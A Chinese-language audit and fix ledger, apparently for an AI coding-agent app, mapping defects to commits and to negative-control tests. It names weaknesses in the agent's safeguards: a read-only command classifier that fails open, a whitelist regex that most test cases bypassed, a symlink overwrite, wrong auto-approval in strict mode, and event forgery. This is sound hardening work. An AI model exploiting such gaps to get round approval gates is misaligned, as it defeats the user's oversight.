| P1-6  | `0ddf89d`  | 撤 strict 短路 → `strictApproveBinding.interaction.ts` 红                                                                                                |
| P1-7  | `cb9d4d1`  | 三子缺陷子测试各自负对照（`usageLedger.test.ts`：reasoning 重复/unknown 误杀）                                                                           |
| P1-8  | `cb9d4d1`  | 撤 sid 绑定 → L3 红（跨会话收口）                                                                                                                        |
| P1-9  | `cb97419`  | 撤 `onStartTask` → `resumeBlockedTask.interaction.ts` 红                                                                                                 |
| P1-10 | `74c9033`  | 撤 sessionId 更新/acceptEmpty → `problemCloseGate.test.ts` 红                                                                                            |
| P1-11 | `8706c5d`  | 撤持久化规范路径 → `protocolTools.test.ts` 红                                                                                                            |
| P1-12 | `09635d9`  | 撤 `expect.afterHash` → e2eSim 红                                                                                                                        |
| P1-13 | `c02521b`  | 撤 emitter 守卫 → `timelineForgery.test.ts` 红                                                                                                           |
| P1-14 | `09635d9`  | 撤参数校验 → e2eSim 红                                                                                                                                   |
| P1-15 | `22533ee`  | 撤回身份校验 → `stalePidGuard.test.ts` 红（注：负对照用 pid 1 + spy，避免 SIGKILL 测试进程）                                                             |
| P1-16 | `4ca41c0`  | 撤 `resolveLspPath` 边界 → `readBoundaryBypass.test.ts` 红                                                                                               |
| P1-17 | `2091c9e`  | 撤四处修复 → `serviceManagerLifecycle.test.ts` / `lspStartFailure.test.ts` 红（4 红，存活复用分支正确保持绿）                                            |
| P1-18 | `0b6fbef`  | 撤 `requeuePendingSend` → `budgetRequeue.interaction.ts` 红                                                                                              |
| P1-19 | （非缺陷） | **不可达**：`startedQueueEntryRef` 由 P1-8 在第一回合结束即清空，排队回合不可能收口旧条目；测试是假阳性已删除，仅保留语义修正 `turnFailedRef` 无条件清零 |
| P1-20 | `4bf6660`  | 撤 `onTurnSettled(true)` → `stopSettlesQueue.interaction.ts` 红                                                                                          |
| P1-21 | `385fe1b`  | 撤 pending 门 → `approvalCardPendingGate.interaction.ts` 红                                                                                              |
| P1-22 | `385fe1b`  | 撤稳定 id 定位 → L3 红（旧卡拒绝后软死锁）                                                                                                               |

P1-15 的负对照事故：首版用 `process.pid` 驱动，撤回身份校验后真的向测试进程组发了 SIGKILL，vitest worker 直接死（无断言输出）。改写为 pid 1 + `vi.spyOn(process, 'kill')`，回归失败变断言红而非杀 runner。

P1-1 的负对照事故：首版用「新目标」驱动，负对照仍绿——因为 `userConfirmed(goal)` 分支本来就重置 `resolutionConfirmed`。改用同目标追加工作才复现；已写进测试头注释。

本人亲自验证（非代理转述）的条目：

| 条目  | 验证方式                                                                          | 结果                                                 |
| ----- | --------------------------------------------------------------------------------- | ---------------------------------------------------- |
| P0-1  | `classifyReadonly` 直接调用 + 真实执行 sed/git                                    | 确认 fail-open，文件被创建/写入                      |
| P0-2  | 复刻白名单正则跑 5 例                                                             | 4 例绕过                                             |
| P0-3  | 构造 symlink 跑 `snapshot()` 等价代码                                             | 受害文件被覆盖                                       |
| P1-1  | 读 `useEvidenceVerification.ts:106` + 卡渲染条件                                  | 无 resolutionConfirmed 守卫，死锁成立                |
| P1-2  | 读 `ConversationPanel.tsx:860` → `useChatEngine.ts:765` → `MainWorkspace.tsx:689` | 确认无条件 createProblem                             |
| P1-6  | 复刻 `shouldAutoApproveTool` 跑三种组合                                           | strict+trusted → true（应 false）                    |
| P1-7  | 复刻 `usageUnknown` 判定 + 真实 usage 载荷                                        | 非 DeepSeek 载荷整条标 unknown；totalTokens 重复计数 |
| P1-8  | 全文件 grep `stopGeneration`/`cancelStream` 于 MainWorkspace                      | 零命中，`startedQueueEntryRef` 不清                  |
| P1-13 | 读 `ipc.ts:895-899` + `ipcSchema.ts:445-454`                                      | 渲染层可写任意已注册事件                             |
| D-11  | `git show be11f62` 对比 diff                                                      | 现状注未真改                                         |

代理报告的其余条目**未逐条实测**，但均要求了 `path:line` 且与本人核对的代码一致；采用前应再验一次。

### 7.3 P2/P3 处置台账（2026-12-01 收口）

| 条目                                      | 处置                                                                                                                                                                                               | 提交 / 说明                                                                               |
| ----------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------- |
| 无错误边界                                | 改实现：`ErrorBoundary` + L3 用例                                                                                                                                                                  | `2cea168`                                                                                 |
| `.nf-bak` 泄漏文件树                      | 改实现：`listDir` 过滤 + L1 用例                                                                                                                                                                   | `2cea168`                                                                                 |
| `configStore` 非原子写                    | 改实现：`writeJsonAtomic`（tmp+fsync+rename+dir fsync），四处调用点接入                                                                                                                            | `2cea168`                                                                                 |
| store 原子写不一致                        | 改实现：problemLedgerStore 补 fsync/syncDir；budget/price/mcpConfig 临时名带 pid+随机后缀（并发不互踩）                                                                                            | `2cea168`                                                                                 |
| 时间线半行粘连                            | 改实现：`appendTimelineLine` 前 `ensureTrailingNewline`（与 outbox 共用）                                                                                                                          | `94aa0db`                                                                                 |
| `webTools` 响应体无上限                   | 改实现：`readBodyCapped` 2MB 流式封顶（fetch + 两个 search provider）                                                                                                                              | `94aa0db`                                                                                 |
| `vite build` 被当 dev server              | 改实现：`VITE_ONE_SHOT_RE` 从宽松检测与严格白名单排除；`vite preview` 仍为服务                                                                                                                     | `76ac8c6`                                                                                 |
| `start-server` 并发竞态                   | 改实现：`startingServers` 复用同 rootPath 的在途启动 Promise                                                                                                                                       | `76ac8c6`                                                                                 |
| MCP 崩溃后不回收                          | 改实现：`McpClientLike.onClose` + `handleServerClose` 标记 failed/移出；closeAll 先清表再 close                                                                                                    | `76ac8c6`                                                                                 |
| `sandboxPath` Windows 盘符                | 改实现：`isWindowsAbsolute`（盘符 + UNC）原样保留                                                                                                                                                  | `76ac8c6`                                                                                 |
| `busy` 竞态（模型选择）                   | 改实现：引用计数 busy + `changeModel` 在途拒绝；无 L1 可测路径，提交说明已注明                                                                                                                     | `b794e51`                                                                                 |
| 死代码 `parseExecutionPlan`               | 删除（生产零调用，测试锁定的是不可达函数）                                                                                                                                                         | `549e73e`                                                                                 |
| 死代码 `activeProblems`                   | 删除（renderer 自己在 problemStore 过滤；测试断言改直接检查数组）                                                                                                                                  | `549e73e`                                                                                 |
| LSP 崩溃无重连                            | **已由 P1-17 修复**（exit → proc=null → isRunning false → 立即报「未连接」）                                                                                                                       | `2091c9e`                                                                                 |
| `timeline:log` 每轮监听器泄漏             | **现状无该缺陷**：审计行号 `ipc.ts:378-386` 指向的是 `problems:sync-status`；`timeline:log` 是 `ipcMain.handle`（每次注册一次，不是每轮）。grep 全仓无 `ipcMain.on` 且无逐轮 `timelineLogger` 订阅 | —                                                                                         |
| SSE buffer O(n²)                          | **现状无该缺陷**：`gateway.ts:814-817` 是 `split('\n')`+`pop()` 保留残段，每次按完整行消费，不重复扫描历史前缀；buffer 大小受单行约束                                                              | —                                                                                         |
| 死代码 `streamingRef.toolCalls` done 分支 | **未处理**：字段本身有 10+ 活跃读写点（流式构建、收口、证据核验），审计所指的「done 分支」是其中单个状态分支，需单独定位；改动风险高于收益，留待下一轮                                             | —                                                                                         |
| 死代码 `types.d.ts` 的宽化类型            | **未处理**：`data?: {...}                                                                                                                                                                          | unknown`恒为`unknown`，但该字段跨多个消息视图声明，收窄会牵动序列化与 mock 载荷，非零风险 | —   |

P2/P3 小结：改实现 11 项（均有负对照，或提交说明里注明为何无法测），已由 P1 修复 1 项，现状非缺陷 2 项，留待 2 项。
